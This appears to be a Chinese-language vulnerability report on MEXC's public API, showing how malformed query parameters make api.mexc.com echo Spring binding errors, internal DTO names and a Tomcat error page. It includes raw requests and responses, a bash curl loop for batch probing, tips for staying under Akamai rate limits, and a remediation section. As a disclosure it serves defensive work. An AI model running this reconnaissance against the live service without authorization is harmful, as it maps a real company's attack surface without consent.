# MEXC api.mexc.com /api/v3 未鉴权 Spring 校验/绑定异常信息泄露

## 结论
匿名即可让 api.mexc.com 的 /api/v3 查询接口回显：
- Spring 校验框架内部类 `org.springframework.validation.BeanPropertyBindingResult` 及完整 Field error（字段名、rejected value、codes 数组、default message）
- 内部 DTO 类名 `openAvgPriceRequest` / `openKlineQueryRequest`
- Java 异常原文 `java.lang.NumberFormatException: For input string: "abc"`、目标类型 `java.lang.Long`
- 部分绑定异常落到 Apache Tomcat 默认 400 页 → 后端栈 Spring Boot + Tomcat 进一步暴露

影响面：不直接读数据，属信息泄露/攻击面测绘。价值在于确认框架栈、拿到内部对象与字段名、为后续精确构造请求和已知 Spring 系缺陷定位提供输入。定级 low。

## 前置
- 公网可达 `https://api.mexc.com:443`
- 无需账号、Cookie、API Key、签名、Referer
- 前置有 Akamai（响应头含 `akamai-grn`、`x-cache: NotCacheable from child`），低频率请求不会被拦
- 本环境：经平台记录代理 mitmproxy 出口可复现；偶发 `curl: (35) TLS connect error: ... unexpected eof while reading` 属代理抖动，串行重试或 `--noproxy '*'` 直连即可

## 复现（三发）

### 1) 缺参 → 校验错误，回显 DTO 名与校验码
```
GET /api/v3/avgPrice HTTP/2
Host: api.mexc.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
```
```
HTTP/2 400
content-type: application/json
content-length: 495

{"code":400,"msg":"org.springframework.validation.BeanPropertyBindingResult: 1 errors\nField error in object 'openAvgPriceRequest' on field 'symbol': rejected value [null]; codes [NotEmpty.openAvgPriceRequest.symbol,NotEmpty.symbol,NotEmpty.java.lang.String,NotEmpty]; arguments [org.springframework.context.support.DefaultMessageSourceResolvable: codes [openAvgPriceRequest.symbol,symbol]; arguments []; default message [symbol]]; default message [must not be empty]","timestamp":1794960445946}
```

### 2) 类型错误 → 绑定异常，回显 DTO 名 + Java 目标类型 + 异常原文
```
GET /api/v3/klines?symbol=BTCUSDT&interval=1m&startTime=abc HTTP/2
Host: api.mexc.com
```
```
HTTP/2 400
content-type: application/json
content-length: 713

{"code":400,"msg":"org.springframework.validation.BeanPropertyBindingResult: 1 errors\nField error in object 'openKlineQueryRequest' on field 'startTime': rejected value [abc]; codes [typeMismatch.openKlineQueryRequest.startTime,typeMismatch.startTime,typeMismatch.java.lang.Long,typeMismatch]; arguments [...]; default message [Failed to convert property value of type 'java.lang.String' to required type 'java.lang.Long' for property 'startTime'; nested exception is java.lang.NumberFormatException: For input string: \"abc\"]","timestamp":1794960447489}
```

### 3) 数组形态入参 → 容器默认错误页（Tomcat 指纹）
```
GET /api/v3/klines?symbol[]=BTCUSDT&interval=1m HTTP/2
Host: api.mexc.com
```
```
HTTP/2 400
<!doctype html><html lang="en"><head><title>HTTP Status 400 – Bad Request</title>...
（Apache Tomcat 默认错误页）
```

### 对照：不是所有缺参都泄露
```
GET /api/v3/klines            → {"code":700004,"msg":"Mandatory parameter 'interval' was not sent, was empty/null, or malformed.","timestamp":...}
GET /api/v3/depth?symbol=BTCUSDT&limit=999999999999999999 → {"msg":"For input string: \"999999999999999999\"","code":400}
```
前者走业务层参数校验兜底（零框架信息），后者只回裸异常字符串（无类名）。**必须构造“字段存在但类型/取值非法”** 才能打到 Spring 绑定异常分支。

## 判据
响应 `msg` 中命中任一即可定性：
- `org.springframework.validation.BeanPropertyBindingResult`
- `object '<xxxRequest>'`
- `java.lang.NumberFormatException` / `typeMismatch.java.lang.*`
- 或响应体为 Apache Tomcat 默认 400 HTML

## 批量测绘脚本
```bash
#!/usr/bin/env bash
# 用法: bash mexc_dto_probe.sh
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
B='https://api.mexc.com/api/v3'
# 缺参探测（对每个 endpoint 各一发）
for p in avgPrice ticker/price depth klines trades exchangeInfo time; do
  printf '\n== /%s (no param)\n' "$p"
  curl -sS -m 15 -k -A "$UA" "$B/$p" | head -c 400; echo
  sleep 2
done
# 类型错误探测：已知参数塞非法时间/超长数字
for q in 'klines?symbol=BTCUSDT&interval=1m&startTime=abc' \
         'klines?symbol=BTCUSDT&interval=1m&endTime=abc' \
         'depth?symbol=BTCUSDT&limit=abc'; do
  printf '\n== /%s\n' "$q"
  curl -sS -m 15 -k -A "$UA" "$B/$q" | head -c 600; echo
  sleep 2
done
```

## 失败时的常见原因
1. 只做了“不带参数”的请求 → 命中业务 700004 兜底，看不到框架信息；必须改做类型错误。
2. 走了一个会改写响应的中间代理 → 出现空体/伪 502；`--noproxy '*'` 或换出口重试。
3. 频率过高被 Akamai 限速/挑战 → 串行 ≥2s、单端点 ≤2 发，先做阴性对照（对一个不存在的路径看是否仍返回 JSON 400）。
4. 端点本身用 try/catch 统一包了异常 → 只回 `{"code":-1121,"msg":"Invalid symbol."}` 之类的业务串，属正常，换端点。

## 处置建议
统一异常处理：对参数绑定/校验异常只返回稳定的业务错误码与固定文案，禁止把 `BindingResult.toString()`、异常 message、内部类名写入响应；生产环境关闭 `spring.mvc.problemdetails`/自定义 handler 的细节透出，并将容器默认错误页替换为统一 JSON。